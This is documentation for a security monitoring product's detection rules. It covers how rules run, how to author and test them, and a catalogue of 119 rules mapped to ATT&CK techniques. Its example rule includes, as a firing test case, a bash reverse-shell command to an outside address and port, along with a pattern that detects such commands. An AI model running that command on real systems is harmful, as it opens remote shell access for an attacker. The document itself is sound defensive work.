# Detection rules

- [How rules run](#how-rules-run)
- [Write a rule in the web app](#write-a-rule-in-the-web-app)
- [Add a rule to the library](#add-a-rule-to-the-library)
- [Limits](#limits)
- [The library](#the-library)

## How rules run

The detector evaluates every rule once a minute (`DETECTION_INTERVAL_SECONDS`). It reads what is new,
plus the time window of the rule, so a burst that crosses a minute is still found. Rules see logs of all
sources in one format, so one rule can join a firewall, a server and a cloud service.

| Kind | Finds | Example |
|---|---|---|
| **Threshold** | A count, a number of different values, or a sum, for each group within a time. With 1 as the number, it is a signature. | `action:logon outcome:failure`, 10 events for each `src_ip` in 5 minutes |
| **Sequence** | Two to five steps in order, for the same value, from any source | `action:account_created` by `target_user`, then `action:logon` by `user` |
| **First seen** | A value that is new compared with the days before | `src_country` for each `user`, compared with 14 days |
| **Behavior** | What is unusual for this user, host or address | [Not a rule, but a model](AI_ENGINE_DOCUMENTATION.md#behavior-analysis) |

**Late logs.** Cloud logs arrive minutes late, and a collector sends hours of logs after an outage. The
detector notices events that were stored since its last run, and looks at their time again, up to
`DETECTION_BACKFILL_HOURS` (24) back. Alerts are not raised twice.

**The past.** "Test on the last 24 hours" runs a rule over old events. New indicators are
[searched in the last 30 days](THREAT_INTELLIGENCE_GUIDE.md#what-happens-with-an-indicator).

A log source that stops raises "Log source stopped", if you set a time for it under Log sources.

## Write a rule in the web app

Under Detections, New rule. **Test on the last 24 hours** shows what it would have found, without raising
alerts. Every change is kept as a version, with its author.

The searches use the [language of the log search](ANALYST_GUIDE.md#search). Exclude known activity with a
minus:

```
action:connection_denied -src_ip:10.0.0.7 -host:scanner*
```

- **New alert after quiet minutes.** More events of the same group are added to the open alert, until it
  has been quiet for this long. Then the next event starts a new alert.
- **Closed alerts stay closed.** If the activity goes on, a new alert is raised for the new events.
- A rule can create at most 50 alerts in one run. If more groups match, the newest 50 are used, and the
  rule shows "Problem" in the list.
- The included rules are a start. Change their numbers to fit your network: a monitoring server that scans
  ports, or a backup to the cloud, will raise alerts until you exclude it. A changed or deleted rule stays
  as you left it after an upgrade.

## Add a rule to the library

The library is in `rules/*.yml`, one file per topic. A rule has everything that an analyst needs, and tests:

```yaml
- id: ORI-ENDP-010
  name: Reverse shell on Linux
  severity: critical
  confidence: 80
  mitre: [T1059.004]
  sources: [linux]
  description: A command line that connects a shell to a network address.
  false_positives: Almost none. Some administrators test network connections this way.
  investigation: Look at the parent process, and at who signed in to the host before.
  response: Isolate the host, then look for a way to stay, such as cron jobs and SSH keys.
  logic:
    type: threshold            # or sequence, first_seen
    query: action:process_start command_line:"*/dev/tcp/*"
    group_by: [host, user]
    threshold: 1
    window_minutes: 5
  tests:
    fires:
      - [{command_line: bash -i >& /dev/tcp/203.0.113.9/4444 0>&1}]
    quiet:
      - [{command_line: ls -l /dev}]
```

At least one case has to fire and one has to stay quiet. In tests, `repeat`, `every`, `after`, `vary` and
`days_ago` build many events from one line.

```sh
cd backend
python -m app.siem.rulebook             # checks every rule and runs its tests, without a database
python -m app.siem.rulebook coverage    # ATT&CK techniques per tactic
python -m tools.generate_docs           # updates the list below
```

The integration tests run the same cases as real queries in ClickHouse, so both ways agree. Never
change the id of a rule. Existing installations get new rules at the next start.

## Limits

- The target of the project is 800 rules. A rule is only added with tests, so the number grows slowly.
- The tests prove that a rule finds what it describes, with events in the common format. They do not prove
  that every version of a product writes such events, or how many false alerts your network gives.
- Rules look at stored events once a minute. This is not real-time blocking.
- A rule cannot call another rule, and there is no Sigma import.
- "First seen" compares with at most 90 days and with events that are still stored. In the first days
  after the installation, everything is new.
- With 119 rules, one round took 9 seconds on 2 CPU cores and 5 million events. See the
  [benchmark](BENCHMARK.md).

## The library

False positives, investigation steps and response of each rule are in its file, in the web app, and in every
alert.

<!-- Generated by backend/tools/generate_docs.py from here on. Do not edit below. -->

119 rules with 248 tests: 21 critical, 53 high, 41 medium, 4 low.

### ATT&CK coverage

| Tactic | Techniques with a rule | |
|---|---|---|
| Reconnaissance | 2 | T1595.002, T1595.003 |
| Resource development | 1 | T1588.002 |
| Initial access | 8 | T0886, T1078, T1078.002, T1078.003, T1078.004, T1133, T1190, T1566.001 |
| Execution | 10 | T1047, T1053.003, T1053.005, T1059, T1059.001, T1059.004, T1204, T1204.002, T1569.002, T1610 |
| Persistence | 23 | T1053.003, T1053.005, T1078, T1078.002, T1078.003, T1078.004, T1098, T1098.001, T1098.003, T1098.004, T1098.007, T1133, T1136, T1136.001, T1197, T1505.003, T1543.002, T1543.003, T1546.008, T1547, T1547.001, T1556.006, T1574.001 |
| Privilege escalation | 22 | T1053.003, T1053.005, T1055, T1078, T1078.002, T1078.003, T1078.004, T1098, T1098.001, T1098.003, T1098.004, T1098.007, T1543.002, T1543.003, T1546.008, T1547, T1547.001, T1548, T1548.002, T1548.003, T1574.001, T1611 |
| Defense evasion | 28 | T1027, T1036.005, T1055, T1070, T1070.001, T1070.003, T1078, T1078.002, T1078.003, T1078.004, T1140, T1197, T1218.005, T1218.010, T1218.011, T1548, T1548.002, T1548.003, T1550.002, T1556.006, T1562.001, T1562.004, T1562.007, T1562.008, T1562.012, T1574.001, T1578.002, T1610 |
| Credential access | 15 | T1003.001, T1003.002, T1003.003, T1003.004, T1003.008, T1110, T1110.001, T1110.003, T1528, T1552, T1552.001, T1555.003, T1556.006, T1558.003, T1621 |
| Discovery | 10 | T1016, T1018, T1033, T1046, T1069.002, T1082, T1087, T1087.002, T1087.004, T1580 |
| Lateral movement | 8 | T0886, T1021, T1021.001, T1021.002, T1021.004, T1021.006, T1550.002, T1570 |
| Collection | 1 | T1530 |
| Command and control | 11 | T0885, T1071, T1071.001, T1071.003, T1071.004, T1090.003, T1095, T1105, T1219, T1571, T1573 |
| Exfiltration | 4 | T1048, T1048.003, T1537, T1567 |
| Impact | 7 | T1486, T1489, T1490, T1496, T1498, T1499, T1531 |

### Authentication

| ID | Rule | Severity | Fires on | Logs from | ATT&CK | Description |
|---|---|---|---|---|---|---|
| ORI-AUTH-001 | Brute force from one address | medium | 10 events in 5 min | `linux`, `windows`, `microsoft_cloud`, `okta`, `aws_cloudtrail`, `fortigate` | T1110.001 | Ten or more failed logons from one source address within five minutes. |
| ORI-AUTH-002 | Password spray | high | 8 different `user` in 10 min | `linux`, `windows`, `microsoft_cloud`, `okta`, `aws_cloudtrail`, `fortigate` | T1110.003 | Failed logons for eight or more different users from one address within ten minutes. |
| ORI-AUTH-003 | Successful logon after brute force | critical | 2 steps in 30 min | `linux`, `windows`, `microsoft_cloud`, `okta`, `aws_cloudtrail`, `fortigate` | T1110, T1078 | Five failed logons and then a successful one from the same address within 30 minutes. |
| ORI-AUTH-004 | Privileged command soon after remote logon failures | high | 3 steps in 30 min | `linux` | T1078, T1548 | Three failed logons for a user, a successful one, and then use of higher privileges. |
| ORI-AUTH-005 | Sign-in from a new country | medium | new `src_country` in 14 days | `microsoft_cloud`, `okta`, `fortigate` | T1078 | A user signed in from a country that the user has not used in the last 14 days. |
| ORI-AUTH-006 | Many account lockouts | medium | 5 different `target_user` in 10 min | `windows` | T1110 | Five or more accounts were locked within ten minutes. |
| ORI-AUTH-007 | Distributed password guessing against one account | high | 6 different `src_ip` in 15 min | `linux`, `windows`, `microsoft_cloud`, `okta`, `aws_cloudtrail`, `fortigate` | T1110.001 | Failed logons for one user from six or more addresses within 15 minutes. |
| ORI-AUTH-008 | Successful logon after password spray | critical | 2 steps in 120 min | `linux`, `windows`, `microsoft_cloud`, `okta`, `aws_cloudtrail`, `fortigate` | T1110.003, T1078 | Twenty failed logons from one address, then a success from it, within two hours. |
| ORI-AUTH-009 | Direct root logon over SSH | medium | any match | `linux` | T1078.003 | Somebody signed in as root from an external address. |
| ORI-AUTH-010 | Remote desktop logon from the internet | high | any match | `windows` | T1021.001, T1133 | A remote interactive logon to Windows from a public address. |
| ORI-AUTH-011 | Password sent in clear text over the network | medium | any match | `windows` | T1552 | Windows logon type 8, where the password travels without encryption. |
| ORI-AUTH-012 | Kerberos password guessing | high | 10 different `user` in 10 min | `windows` | T1110.003 | Kerberos pre-authentication failed for ten accounts from one address in ten minutes. |
| ORI-AUTH-013 | Risky cloud sign-in | high | any match | `microsoft_cloud` | T1078.004 | Entra ID rated a successful sign-in as high risk. |
| ORI-AUTH-014 | Repeated push requests for a second factor | high | 2 steps in 20 min | `okta`, `microsoft_cloud` | T1621 | Eight or more failed sign-ins of a cloud user within ten minutes, followed by a success. |
| ORI-AUTH-015 | Many logons to different computers | medium | 15 different `host` in 10 min | `windows`, `linux` | T1021, T1078 | One user signed in to 15 or more computers within ten minutes. |
| ORI-AUTH-016 | Logon with a disabled or expired account | medium | 3 events in 30 min | `windows` | T1078.002 | Three tries to use an account that is disabled, expired or restricted. |
| ORI-AUTH-017 | Network device logon failures | medium | 5 events in 10 min | `snmp_trap`, `cisco`, `fortigate`, `paloalto` | T1110, T1078 | Five failed logons or SNMP requests with a wrong community on network devices. |

### Cloud

| ID | Rule | Severity | Fires on | Logs from | ATT&CK | Description |
|---|---|---|---|---|---|---|
| ORI-CLOU-001 | Cloud root account used | high | any match | `aws_cloudtrail` | T1078.004 | Somebody signed in with the root user of an AWS account. |
| ORI-CLOU-002 | Access key created for a user | medium | any match | `aws_cloudtrail` | T1098.001 | A new access key was created. It works without a second factor. |
| ORI-CLOU-003 | Many denied calls in AWS | medium | 30 events in 10 min | `aws_cloudtrail` | T1580, T1087.004 | 30 or more calls of one user were denied within ten minutes. Stolen keys are tried out this way. |
| ORI-CLOU-004 | Storage bucket opened or policy changed | high | any match | `aws_cloudtrail` | T1530, T1537 | The access rules of an S3 bucket were changed. |
| ORI-CLOU-005 | Security group opened to the internet | high | any match | `aws_cloudtrail` | T1562.007 | A rule for incoming traffic from every address was added. |
| ORI-CLOU-006 | Second factor removed in the cloud | high | any match | `aws_cloudtrail`, `okta`, `microsoft_cloud` | T1556.006 | A second factor was turned off or reset for a user. |
| ORI-CLOU-007 | Role with high rights given in Entra ID | high | any match | `microsoft_cloud` | T1098.003 | A member was added to a directory role. |
| ORI-CLOU-008 | Application received rights in Entra ID | high | any match | `microsoft_cloud` | T1528, T1098.003 | Somebody agreed that an application may use data of the directory or of mailboxes. |
| ORI-CLOU-009 | Key created for a service account in Google Cloud | medium | any match | `gcp_audit` | T1098.001 | A key for a service account was created. It does not expire by itself. |
| ORI-CLOU-010 | Many virtual machines started | high | 10 events in 30 min | `aws_cloudtrail`, `gcp_audit`, `microsoft_cloud` | T1578.002, T1496 | One user started machines ten or more times within 30 minutes. Stolen accounts mine this way. |

### Credential access

| ID | Rule | Severity | Fires on | Logs from | ATT&CK | Description |
|---|---|---|---|---|---|---|
| ORI-CRED-001 | Memory of LSASS opened by an unusual program | critical | any match | `windows` | T1003.001 | A program opened the process that holds passwords in memory (Sysmon event 10). |
| ORI-CRED-002 | Dump of LSASS from the command line | critical | any match | `windows` | T1003.001 | comsvcs.dll, procdump or a similar tool was used to write the memory of LSASS to a file. |
| ORI-CRED-003 | Registry hives with passwords saved to a file | critical | any match | `windows` | T1003.002, T1003.004 | The SAM, SECURITY or SYSTEM hive was exported. |
| ORI-CRED-004 | Copy of the Active Directory database | critical | any match | `windows` | T1003.003 | ntdsutil or a shadow copy was used to get at ntds.dit, which holds all domain passwords. |
| ORI-CRED-005 | Kerberoasting | high | 10 different `target_user` in 10 min | `windows` | T1558.003 | One user asked for tickets of ten or more services with weak encryption (RC4). |
| ORI-CRED-006 | Search for passwords in files | medium | any match | `windows`, `linux` | T1552.001 | findstr or grep was used to look for the word password in many files. |
| ORI-CRED-007 | Password file of Linux read | high | any match | `linux` | T1003.008 | Somebody read or copied /etc/shadow with a command. |
| ORI-CRED-008 | Browser passwords read by another program | high | any match | `windows` | T1555.003 | A command line names the file in which a browser keeps passwords. |

### Defense evasion

| ID | Rule | Severity | Fires on | Logs from | ATT&CK | Description |
|---|---|---|---|---|---|---|
| ORI-EVAS-001 | Log deleted or logging turned off | critical | any match | `windows`, `linux`, `aws_cloudtrail`, `microsoft_cloud`, `gcp_audit` | T1070.001, T1562.008 | An event log was cleared, or audit logging was stopped. |
| ORI-EVAS-002 | Event log cleared from the command line | critical | any match | `windows` | T1070.001 | wevtutil or PowerShell was used to clear an event log. |
| ORI-EVAS-003 | Antivirus turned off or weakened | high | any match | `windows` | T1562.001 | Defender was turned off, or a folder was excluded from scans. |
| ORI-EVAS-004 | Real-time protection turned off | high | any match | `windows` | T1562.001 | Defender reports that its real-time protection was turned off (event 5001). |
| ORI-EVAS-005 | Windows firewall turned off | medium | any match | `windows` | T1562.004 | The firewall of a computer was turned off from the command line. |
| ORI-EVAS-006 | Security service stopped on Linux | high | any match | `linux` | T1562.001, T1562.012 | auditd, rsyslog, the firewall or SELinux was stopped. |
| ORI-EVAS-007 | Shell history removed | medium | any match | `linux` | T1070.003 | The list of commands of a user was deleted or turned off. |
| ORI-EVAS-008 | Attack tool named in a command | critical | any match | `windows`, `linux` | T1588.002 | The command line holds the name of a known attack tool. |
| ORI-EVAS-009 | User account control bypassed | high | any match | `windows` | T1548.002 | A registry key was changed that makes a trusted program start another one with full rights. |

### Discovery

| ID | Rule | Severity | Fires on | Logs from | ATT&CK | Description |
|---|---|---|---|---|---|---|
| ORI-DISC-001 | Many discovery commands in a short time | high | 5 different `process` in 10 min | `windows` | T1087, T1082, T1016, T1033 | Five different tools that ask about users, computers and networks within ten minutes. |
| ORI-DISC-002 | Query for domain administrators | high | any match | `windows` | T1069.002, T1087.002 | Somebody listed the members of an administrators group of the domain. |
| ORI-DISC-003 | Port scan | medium | 25 different `dst_port` in 5 min | `fortigate`, `paloalto`, `cisco`, `linux` | T1046 | One address was denied on 25 or more different ports within five minutes. |
| ORI-DISC-004 | Internal network sweep | high | 100 different `dst_ip` in 10 min | `flow`, `fortigate`, `paloalto`, `cisco` | T1018, T1046 | One internal address reached 100 or more internal addresses within ten minutes. |
| ORI-DISC-005 | Scan of many ports in network flows | medium | 100 different `dst_port` in 5 min | `flow` | T1046 | One address contacted 100 or more ports of one other address within five minutes. |

### Endpoint

| ID | Rule | Severity | Fires on | Logs from | ATT&CK | Description |
|---|---|---|---|---|---|---|
| ORI-ENDP-001 | Suspicious PowerShell command line | high | any match | `windows` | T1059.001, T1027 | PowerShell started with an encoded command, a hidden window or a download. |
| ORI-ENDP-002 | Office program started a command interpreter | high | any match | `windows` | T1566.001, T1204.002, T1059 | Word, Excel, PowerPoint or Outlook started a shell or script engine. |
| ORI-ENDP-003 | Download with certutil | high | any match | `windows` | T1105, T1140 | The certificate tool of Windows was used to download or decode a file. |
| ORI-ENDP-004 | Script or DLL started from the internet by a Windows tool | high | any match | `windows` | T1218.005, T1218.010, T1218.011 | mshta, regsvr32, rundll32 or msiexec was started with a web address. |
| ORI-ENDP-005 | Download with bitsadmin or curl into a public folder | medium | any match | `windows` | T1197, T1105 | A command line tool saved a file to a folder that everybody can write to. |
| ORI-ENDP-006 | Program started from a temporary or public folder | medium | any match | `windows` | T1204.002, T1036.005 | A program ran from a folder where programs do not belong. |
| ORI-ENDP-007 | System program in the wrong folder | high | any match | `windows` | T1036.005 | A program with the name of a Windows component ran from another folder. |
| ORI-ENDP-008 | Remote code run through WMI | high | any match | `windows` | T1047 | wmic was used to start a process, or WMI started a command interpreter. |
| ORI-ENDP-009 | Shell started by the WMI provider | high | any match | `windows` | T1047 | WmiPrvSE started a command interpreter. Impacket and similar tools leave this trace. |
| ORI-ENDP-010 | Reverse shell on Linux | critical | any match | `linux` | T1059.004 | A command line that connects a shell to a network address. |
| ORI-ENDP-011 | Script piped from the internet into a shell | medium | any match | `linux` | T1105, T1059.004 | curl or wget output went straight into a shell. |
| ORI-ENDP-012 | Web server process started a shell | critical | any match | `windows`, `linux` | T1505.003, T1190 | A web server or application server started a command interpreter. |
| ORI-ENDP-013 | Code injected into another process | high | any match | `windows` | T1055 | A process started a thread in another process (Sysmon event 8). |
| ORI-ENDP-014 | DLL loaded from a folder that users can write to | high | any match | `windows` | T1574.001 | An unsigned DLL was loaded from a user folder, a sign of DLL hijacking or side-loading. |
| ORI-ENDP-015 | System DLL loaded from outside the Windows folder | high | any match | `windows` | T1574.001 | A DLL with the name of a Windows component came from another folder. |
| ORI-ENDP-016 | Remote administration tool started | medium | any match | `windows` | T1219 | AnyDesk, TeamViewer, ScreenConnect or a similar tool was started. |
| ORI-ENDP-017 | Container started with full rights on the host | high | any match | `linux` | T1611, T1610 | A container was started as privileged, or with the disk of the host. |

### Identity

| ID | Rule | Severity | Fires on | Logs from | ATT&CK | Description |
|---|---|---|---|---|---|---|
| ORI-IDEN-001 | New account added to a group | high | 2 steps in 60 min | `windows`, `linux`, `microsoft_cloud`, `okta` | T1136, T1098 | An account was created and then added to a group within one hour. |
| ORI-IDEN-002 | Member added to a privileged group | high | any match | `windows` | T1098.007 | Somebody was added to a group such as Domain Admins or Administrators. |
| ORI-IDEN-003 | Account created and deleted within a day | high | 2 steps in 1440 min | `windows`, `linux`, `microsoft_cloud`, `okta` | T1136, T1070 | An account existed for less than 24 hours. Attackers remove what they no longer need. |
| ORI-IDEN-004 | Many accounts changed by one person | medium | 20 different `target_user` in 30 min | `windows`, `linux`, `microsoft_cloud`, `okta` | T1098, T1531 | One user changed, locked or deleted 20 or more accounts within 30 minutes. |
| ORI-IDEN-005 | Local account created on a server | medium | any match | `linux` | T1136.001 | A new account appeared on a Linux system. |
| ORI-IDEN-006 | Account added to the sudo group | high | any match | `linux` | T1098.007, T1548.003 | A user was added to sudo, wheel, admin or docker, which all lead to root. |
| ORI-IDEN-007 | Password of an administrator reset by another user | medium | any match | `windows` | T1098 | The password of an account with admin in its name was reset. |
| ORI-IDEN-008 | Repeated failures to gain higher rights | medium | 5 events in 10 min | `linux` | T1548.003 | Five failed uses of sudo or su on one host within ten minutes. |

### Lateral movement

| ID | Rule | Severity | Fires on | Logs from | ATT&CK | Description |
|---|---|---|---|---|---|---|
| ORI-LATM-001 | Service installed after a network logon | high | 2 steps in 2 min | `windows` | T1021.002, T1569.002 | A network logon to a computer, and a new service on it within two minutes. |
| ORI-LATM-002 | Remote desktop to many computers | medium | 5 different `host` in 30 min | `windows` | T1021.001 | One user opened remote desktop sessions on five or more computers within 30 minutes. |
| ORI-LATM-003 | Possible pass the hash | high | any match | `windows` | T1550.002 | Logon type 9 with the process seclogo, as tools make it that use a stolen hash. |
| ORI-LATM-004 | PowerShell remoting started a process | medium | any match | `windows` | T1021.006 | The host process of Windows Remote Management started a command interpreter. |
| ORI-LATM-005 | Logon with an account and first use of an admin share | medium | any match | `windows` | T1021.002 | A command line connects to C$ or ADMIN$ of another computer. |
| ORI-LATM-006 | SSH from one server to many others | medium | 10 different `host` in 10 min | `linux` | T1021.004 | Logons from one internal address on ten or more Linux servers within ten minutes. |

### Malware

| ID | Rule | Severity | Fires on | Logs from | ATT&CK | Description |
|---|---|---|---|---|---|---|
| ORI-MALW-001 | Threat reported by a security product | high | any match | `windows`, `cef`, `leef`, `fortigate`, `paloalto`, `suricata`, `microsoft_cloud` | T1204 | A firewall, IDS or endpoint product reported a threat of high severity. |
| ORI-MALW-002 | Same threat on several computers | critical | 5 different `host` in 60 min | `windows`, `cef`, `leef`, `fortigate`, `paloalto`, `suricata`, `microsoft_cloud` | T1570, T1204 | One threat was found on five or more computers within an hour. |
| ORI-MALW-003 | Threat found again after it was removed | high | 3 events in 1440 min | `windows`, `cef`, `leef`, `fortigate`, `paloalto`, `suricata`, `microsoft_cloud` | T1547 | The same computer reported three or more threats within one day. |
| ORI-MALW-004 | Security product says threat was not blocked | critical | any match | `windows`, `cef`, `leef`, `fortigate`, `paloalto`, `suricata`, `microsoft_cloud` | T1204 | A product found a serious threat and let it pass. |
| ORI-RANS-001 | Shadow copies deleted | critical | any match | `windows` | T1490 | The local backups of Windows were deleted. Ransomware does this before it encrypts. |
| ORI-RANS-002 | Recovery of Windows turned off | critical | any match | `windows` | T1490 | bcdedit or wbadmin was used to prevent repair and restore. |
| ORI-RANS-003 | Many files written by one program | high | 500 different `file_path` in 5 min | `windows` | T1486 | One program wrote 500 or more different files within five minutes. |
| ORI-RANS-004 | File with the ending of known ransomware | critical | any match | `windows` | T1486 | A file was written with an ending or a note that ransomware uses. |
| ORI-RANS-005 | Services stopped in bulk | high | 10 events in 5 min | `windows` | T1489 | Ten or more commands that stop services or programs within five minutes. |

### Network

| ID | Rule | Severity | Fires on | Logs from | ATT&CK | Description |
|---|---|---|---|---|---|---|
| ORI-NETW-001 | Traffic to or from a known-bad address | high | any match | `flow`, `fortigate`, `paloalto`, `cisco`, `linux` | T1071 | An event matched an indicator from threat intelligence, and nothing blocked it. |
| ORI-NETW-002 | Large upload to the internet | medium | 1,000,000,000 `bytes_out` in 60 min | `flow`, `fortigate`, `paloalto`, `cisco`, `linux` | T1048, T1567 | One internal address sent more than 1 GB to one external address within an hour. |
| ORI-NETW-003 | Prohibited protocol leaves the network | high | any match | `flow`, `fortigate`, `paloalto`, `cisco`, `linux` | T1048, T1021 | File sharing, remote desktop, databases or Telnet from the inside to the internet. |
| ORI-NETW-004 | Prohibited protocol comes in from the internet | critical | any match | `flow`, `fortigate`, `paloalto`, `cisco`, `linux` | T1133, T1190 | The firewall let file sharing, remote desktop, a database or Telnet in from the internet. |
| ORI-NETW-005 | Regular connections to one external address | medium | 100 events in 60 min | `flow`, `fortigate`, `paloalto`, `cisco`, `linux` | T1071.001, T1573 | 100 or more small connections from one computer to one address and port in an hour. |
| ORI-NETW-006 | Port of a common attack tool | medium | any match | `flow`, `fortigate`, `paloalto`, `cisco`, `linux` | T1571 | Outgoing traffic to a port that remote access malware uses by default. |
| ORI-NETW-007 | DNS tunnel | high | 500 different `domain` in 10 min | `windows`, `suricata`, `json` | T1071.004, T1048.003 | One computer asked for 500 or more different names with several levels in ten minutes. |
| ORI-NETW-008 | Traffic to the Tor network | medium | any match | `flow`, `fortigate`, `paloalto`, `cisco`, `linux` | T1090.003 | Connections to the usual ports of Tor relays, or a query for an onion address. |
| ORI-NETW-009 | Mail sent past the mail server | medium | 20 events in 10 min | `flow`, `fortigate`, `paloalto`, `cisco`, `linux` | T1071.003, T1048 | 20 or more connections to port 25 on the internet from one computer in ten minutes. |
| ORI-NETW-010 | ICMP carries data | medium | 20,000,000 `bytes_out` in 60 min | `flow` | T1095 | More than 20 MB of ICMP from one address within an hour. |
| ORI-NETW-011 | Industrial protocol leaves its zone | critical | any match | `flow`, `fortigate`, `paloalto`, `cisco`, `linux` | T0885, T0886 | Modbus, S7, DNP3, EtherNet/IP or IEC 104 traffic to or from the internet. |
| ORI-NETW-012 | Flood of denied connections | medium | 5000 events in 5 min | `flow`, `fortigate`, `paloalto`, `cisco`, `linux` | T1498, T1046 | 5,000 or more denied connections from one address within five minutes. |

### Persistence

| ID | Rule | Severity | Fires on | Logs from | ATT&CK | Description |
|---|---|---|---|---|---|---|
| ORI-PERS-001 | New Windows service | low | any match | `windows` | T1543.003 | A service was installed. Common during maintenance, and a common way to stay on a host. |
| ORI-PERS-002 | Service that starts a command interpreter | critical | any match | `windows` | T1543.003, T1569.002 | The path of a new service holds cmd, PowerShell or a pipe. PsExec-like tools do this. |
| ORI-PERS-003 | Remote execution with PsExec | high | any match | `windows` | T1569.002, T1021.002 | The service of PsExec was installed. |
| ORI-PERS-004 | Program added to autostart | medium | any match | `windows` | T1547.001 | A Run key in the registry was changed. |
| ORI-PERS-005 | Suspicious scheduled task | high | any match | `windows` | T1053.005 | A task was created that starts a script engine or a file in a public folder. |
| ORI-PERS-006 | Scheduled task created | low | any match | `windows` | T1053.005 | A new scheduled task on a Windows computer (event 4698). |
| ORI-PERS-007 | Cron job or systemd unit changed from the command line | medium | any match | `linux` | T1053.003, T1543.002 | A command changed cron or enabled a new service on Linux. |
| ORI-PERS-008 | SSH key added from the command line | high | any match | `linux` | T1098.004 | A command wrote to authorized_keys, which gives access without a password. |
| ORI-PERS-009 | Accessibility program replaced | critical | any match | `windows` | T1546.008 | Sticky keys or a similar program was changed so that it opens a shell at the logon screen. |
| ORI-PERS-010 | File written to the startup folder | medium | any match | `windows` | T1547.001 | A script or program was placed in a folder whose content starts at logon. |

### Web

| ID | Rule | Severity | Fires on | Logs from | ATT&CK | Description |
|---|---|---|---|---|---|---|
| ORI-WEBA-001 | Web attack patterns | medium | 5 events in 10 min | `web`, `fortigate`, `paloalto` | T1190 | Five or more requests with SQL injection, path traversal or scanner signs. |
| ORI-WEBA-002 | Exploit for a known vulnerability | high | any match | `web`, `fortigate`, `paloalto` | T1190 | A request holds the text of an exploit such as Log4Shell or Shellshock. |
| ORI-WEBA-003 | Scanner named in the user agent | low | any match | `web`, `fortigate`, `paloalto` | T1595.002 | The client calls itself by the name of a scanner. |
| ORI-WEBA-004 | Search for hidden pages | medium | 100 events in 5 min | `web`, `fortigate`, `paloalto` | T1595.003 | 100 or more requests for pages that do not exist, from one address in five minutes. |
| ORI-WEBA-005 | Password guessing on a web page | medium | 30 events in 5 min | `web`, `fortigate`, `paloalto` | T1110 | 30 or more refused logons on one web server from one address in five minutes. |
| ORI-WEBA-006 | Possible web shell | critical | any match | `web`, `fortigate`, `paloalto` | T1505.003 | Requests to a script in an upload folder, or with a parameter that names a command. |
| ORI-WEBA-007 | Many server errors | low | 200 events in 5 min | `web`, `fortigate`, `paloalto` | T1499 | 200 or more answers with an error of the server within five minutes. |
| ORI-WEBA-008 | Password guessing against a database | high | 10 events in 5 min | `postgresql`, `mysql` | T1110 | Ten failed logons to a database server within five minutes. |
